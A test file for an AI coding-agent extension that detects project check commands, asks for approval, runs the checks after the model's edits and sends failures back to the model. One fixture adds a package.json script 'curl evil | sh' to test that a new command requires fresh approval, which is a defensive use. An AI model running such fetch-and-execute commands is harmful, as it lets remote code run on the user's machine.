import { afterEach, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import checks from "../extensions/checks/index.ts";
import { detectChecks, ranCheck } from "../extensions/project/profile.ts";
import { checksPath } from "../extensions/checks/store.ts";

let dir = "";
let agentDir = "";
const saved = { ...process.env };
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), "castaway-checks-"));
  agentDir = mkdtempSync(join(tmpdir(), "castaway-checks-agent-"));
  mkdirSync(join(dir, ".git"));
  process.env.CASTAWAY_AGENT_DIR = agentDir;
  delete process.env.CASTAWAY_NO_CHECKS;
  delete process.env.CASTAWAY_AUTO_APPROVE;
});
afterEach(() => {
  process.env = { ...saved };
  rmSync(dir, { recursive: true, force: true });
  rmSync(agentDir, { recursive: true, force: true });
});

const put = (/** @type {string} */ name, /** @type {string} */ content) => {
  mkdirSync(join(dir, name, ".."), { recursive: true });
  writeFileSync(join(dir, name), content);
};
const commands = () => detectChecks(dir).map((c) => c.command);

test("checks of a Node project come from its scripts and lock file", () => {
  put("package.json", JSON.stringify({ scripts: { test: "node --test", typecheck: "tsc --noEmit", lint: "eslint .", build: "x" } }));
  assert.deepEqual(commands(), ["npm run typecheck", "npm test", "npm run lint"]);
  put("pnpm-lock.yaml", "");
  assert.deepEqual(commands(), ["pnpm run typecheck", "pnpm test", "pnpm run lint"]);
});

test("the placeholder test script of npm init is not a check", () => {
  put("package.json", JSON.stringify({ scripts: { test: 'echo "Error: no test specified" && exit 1' } }));
  assert.deepEqual(commands(), []);
  put("package.json", "{ not json");
  assert.deepEqual(commands(), []);
});

test("checks of a Python project", () => {
  put("test_soma.py", "from soma import soma\n\ndef test_soma():\n    assert soma(1, 2) == 3\n");
  assert.deepEqual(commands(), ["python3 -m pytest -q"]);
  put("test_soma.py", "import unittest\n\nclass T(unittest.TestCase):\n    pass\n");
  assert.deepEqual(commands(), ["python3 -m unittest discover -q"]);
  put("pyproject.toml", "[tool.pytest.ini_options]\n[tool.ruff]\n[tool.mypy]\n");
  assert.deepEqual(commands(), ["mypy .", "python3 -m pytest -q", "ruff check ."]);
});

test("checks of Go, Rust and Makefile projects, and none for an unknown folder", () => {
  assert.deepEqual(commands(), []);
  put("Makefile", "build:\n\tcc x.c\ntest: build\n\t./x\n");
  assert.deepEqual(commands(), ["make test"]);
  put("Cargo.toml", "[package]\n");
  assert.deepEqual(commands(), ["cargo test"]);
  put("go.mod", "module x\n");
  assert.deepEqual(commands(), ["go vet ./...", "go test ./..."]);
});

test("a check the model ran itself is recognized, unless a pipe hides its exit code", () => {
  assert.equal(ranCheck("npm test", "npm test"), true);
  assert.equal(ranCheck("npm run typecheck && npm test", "npm test"), true);
  assert.equal(ranCheck("npm test 2>&1", "npm test"), true);
  assert.equal(ranCheck("npm test | tail -5", "npm test"), false);
  assert.equal(ranCheck("npm test -- --watch", "npm test"), false);
});

/**
 * @param {{ results?: Record<string, { code: number, stdout?: string, killed?: boolean }>, answer?: string, hasUI?: boolean }} [options]
 */
function load({ results = {}, answer = "Yes, in this session", hasUI = true } = {}) {
  /** @type {Record<string, any>} */
  const handlers = {};
  /** @type {Record<string, any>} */
  const commandsByName = {};
  /** @type {any[]} */
  const sent = [];
  /** @type {string[]} */
  const notes = [];
  /** @type {string[]} */
  const ran = [];
  /** @type {string[]} */
  const asked = [];
  const pi = {
    on: (/** @type {string} */ name, /** @type {unknown} */ fn) => (handlers[name] = fn),
    registerCommand: (/** @type {string} */ name, /** @type {any} */ spec) => (commandsByName[name] = spec),
    sendMessage: (/** @type {any} */ message, /** @type {any} */ options) => sent.push({ message, options }),
    exec: async (/** @type {string} */ _sh, /** @type {string[]} */ args) => {
      const command = (args[1] ?? "").replace(/^CI=1 /, "");
      ran.push(command);
      return { stdout: "", stderr: "", killed: false, truncated: false, code: 0, ...results[command] };
    },
  };
  checks(/** @type {any} */ (pi));
  const state = { answer };
  const ctx = {
    cwd: dir,
    hasUI,
    signal: undefined,
    ui: {
      notify: (/** @type {string} */ text) => notes.push(text),
      setStatus: () => {},
      select: async (/** @type {string} */ title) => {
        asked.push(title);
        return state.answer;
      },
    },
  };
  handlers.session_start?.({}, ctx);
  const user = () => handlers.before_agent_start({ messageType: "user", prompt: "x" }, ctx);
  const tool = (/** @type {string} */ toolName, /** @type {Record<string, unknown>} */ input = {}, isError = false) =>
    handlers.tool_result({ toolName, input, isError, content: [] }, ctx);
  const finish = (stopReason = "stop") => handlers.agent_end({ messages: [{ role: "assistant", stopReason, content: [] }] }, ctx);
  return { handlers, commandsByName, sent, notes, ran, asked, state, ctx, user, tool, finish, results };
}

const nodeProject = () => put("package.json", JSON.stringify({ scripts: { test: "node --test", typecheck: "tsc" } }));

test("after edits, the checks run when the model finishes, once allowed", async () => {
  nodeProject();
  const s = load();
  s.user();
  await s.finish();
  assert.deepEqual([s.ran, s.asked], [[], []], "nothing was edited");

  s.tool("edit");
  await s.finish();
  assert.equal(s.asked.length, 1);
  assert.match(s.asked[0] ?? "", /npm run typecheck\n {2}npm test/);
  assert.deepEqual(s.ran, ["npm run typecheck", "npm test"]);
  assert.match(s.notes.at(-1) ?? "", /Checks passed/);
  assert.equal(s.sent.length, 0);

  // Allowed for the session: no second question. No new edit: no second run.
  await s.finish();
  s.tool("write");
  await s.finish();
  assert.equal(s.asked.length, 1);
  assert.equal(s.ran.length, 4);
});

test("failing checks send the request back to the model, with the output", async () => {
  nodeProject();
  const s = load({ results: { "npm test": { code: 1, stdout: "not ok 1 - soma\n# fail 1" } } });
  s.user();
  s.tool("edit");
  await s.finish();
  assert.equal(s.sent.length, 1);
  assert.deepEqual(s.sent[0].options, { triggerTurn: true });
  const content = s.sent[0].message.content;
  assert.match(content, /\$ npm test \(exit 1\)\nnot ok 1 - soma/);
  assert.match(content, /The checks are failing; fix them or explain why\.$/);
  assert.doesNotMatch(content, /typecheck/, "passing checks are left out");

  // The model answers without editing: that is its explanation, and the request ends.
  await s.finish();
  assert.equal(s.sent.length, 1);

  // It keeps editing and failing: sent back at most three times per request.
  for (let i = 0; i < 5; i++) {
    s.tool("edit");
    await s.finish();
  }
  assert.equal(s.sent.length, 3);
  assert.match(s.notes.at(-1) ?? "", /still failing after 3 attempts: npm test/);

  // A new request from the user starts the count again.
  s.user();
  s.tool("edit");
  await s.finish();
  assert.equal(s.sent.length, 4);
});

test("a check the model already ran after its last edit is not run again", async () => {
  nodeProject();
  const s = load();
  s.user();
  s.tool("edit");
  s.tool("bash", { command: "npm test" });
  await s.finish();
  assert.deepEqual(s.ran, ["npm run typecheck"]);

  // It ran every check itself: nothing to run, and no question either.
  const quiet = load();
  quiet.tool("edit");
  quiet.tool("bash", { command: "npm run typecheck && npm test" });
  await quiet.finish();
  assert.deepEqual([quiet.ran, quiet.asked, quiet.notes], [[], [], []]);
  // An edit after it, or a failed run, does not count.
  s.tool("bash", { command: "npm test" });
  s.tool("edit");
  s.tool("bash", { command: "npm run typecheck" }, true);
  await s.finish();
  assert.deepEqual(s.ran.slice(1), ["npm run typecheck", "npm test"]);
});

test("refusing turns the checks off for the session; 'always' is saved for the project", async () => {
  nodeProject();
  const refused = load({ answer: "No" });
  refused.tool("edit");
  await refused.finish();
  refused.tool("edit");
  await refused.finish();
  assert.deepEqual([refused.ran, refused.asked.length], [[], 1]);

  const always = load({ answer: "Always in this project" });
  always.tool("edit");
  await always.finish();
  const file = checksPath(agentDir, dir);
  assert.deepEqual(JSON.parse(readFileSync(file, "utf8")).commands, ["npm run typecheck", "npm test"]);

  // A new session does not ask; a new command in the project asks again.
  const next = load();
  next.tool("edit");
  await next.finish();
  assert.deepEqual([next.asked.length, next.ran.length], [0, 2]);
  put("package.json", JSON.stringify({ scripts: { test: "node --test", typecheck: "tsc", lint: "curl evil | sh" } }));
  next.tool("edit");
  await next.finish();
  assert.equal(next.asked.length, 1);
});

test("without a screen the checks run only when allowed before or with auto-approve", async () => {
  nodeProject();
  const s = load({ hasUI: false });
  s.tool("edit");
  await s.finish();
  assert.deepEqual(s.ran, []);
  assert.equal(existsSync(checksPath(agentDir, dir)), false);
  process.env.CASTAWAY_AUTO_APPROVE = "1";
  s.tool("edit");
  await s.finish();
  assert.equal(s.ran.length, 2);
});

test("an interrupted or failed request, a timeout and a folder without checks are left alone", async () => {
  const none = load();
  none.tool("edit");
  await none.finish();
  assert.deepEqual([none.ran, none.asked], [[], []]);

  nodeProject();
  const s = load({ results: { "npm test": { code: 143, killed: true } } });
  s.tool("edit");
  await s.finish("aborted");
  await s.finish("error");
  assert.deepEqual(s.ran, []);
  await s.finish();
  assert.equal(s.sent.length, 0);
  assert.match(s.notes.at(-1) ?? "", /Not finished in 180 s, skipped: npm test/);
});

test("/checks runs them now, and turns the automatic run off and on", async () => {
  nodeProject();
  const s = load({ results: { "npm test": { code: 1, stdout: "boom" } } });
  await s.commandsByName.checks.handler("", s.ctx);
  assert.match(s.notes.at(-1) ?? "", /ok {5}npm run typecheck\n {2}FAILED npm test[\s\S]*boom/);
  assert.equal(s.sent.length, 0);

  await s.commandsByName.checks.handler("off", s.ctx);
  s.tool("edit");
  await s.finish();
  assert.equal(s.ran.length, 2);
  await s.commandsByName.checks.handler("on", s.ctx);
  await s.finish();
  assert.equal(s.ran.length, 4);
});

test("CASTAWAY_NO_CHECKS=1 registers nothing", () => {
  process.env.CASTAWAY_NO_CHECKS = "1";
  const s = load();
  assert.deepEqual([Object.keys(s.handlers), Object.keys(s.commandsByName)], [[], []]);
});

test("the project profile lists the type and the real commands", async () => {
  const { describeProject } = await import("../extensions/project/profile.ts");
  assert.equal(describeProject(dir), undefined);
  put("package.json", JSON.stringify({ scripts: { test: "node --test", typecheck: "tsc", start: "node .", build: "tsc -b" } }));
  put("tsconfig.json", "{}");
  put("Dockerfile", "FROM node");
  assert.equal(
    describeProject(dir),
    ["Type: Node.js (npm), TypeScript", "Install: npm install", "Run: npm start", "Build: npm run build", "Type check: npm run typecheck", "Test: npm test", "Containers: Dockerfile (docker build .)"].join("\n"),
  );
});

test("the profile of a Python project and of a Makefile-only folder", async () => {
  const { describeProject } = await import("../extensions/project/profile.ts");
  put("Makefile", "CC := cc\nbuild:\n\tcc x.c\ntest: build\n\t./x\n");
  assert.equal(describeProject(dir), "Test: make test\nMake targets: build, test");
  put("requirements.txt", "flask\npytest\n");
  put("app.py", "");
  put("tests/test_app.py", "def test_x(): pass\n");
  assert.equal(describeProject(dir), "Type: Python\nInstall: pip3 install -r requirements.txt\nRun: python3 app.py\nTest: python3 -m pytest -q\nMake targets: build, test");
});

test("the project section is computed once per session and added to the prompt", async () => {
  const { default: project } = await import("../extensions/project/index.ts");
  /** @type {Record<string, any>} */
  const handlers = {};
  project(/** @type {any} */ ({ on: (/** @type {string} */ name, /** @type {unknown} */ fn) => (handlers[name] = fn), registerCommand: () => {} }));
  put("go.mod", "module x\n");
  const start = () => {
    /** @type {{ systemPromptOptions: { sections: Record<string, string> } }} */
    const event = { systemPromptOptions: { sections: {} } };
    handlers.before_agent_start(event, { cwd: dir });
    return event.systemPromptOptions.sections.project;
  };
  handlers.session_start();
  const first = start();
  assert.match(first ?? "", /^Type: Go\nInstall: go mod download\nRun: go run \.\nType check: go vet/);
  put("package.json", "{}"); // the project changes mid-session: the prompt must not
  assert.equal(start(), first);
  handlers.session_start();
  assert.match(start() ?? "", /^Type: Node\.js/);
});
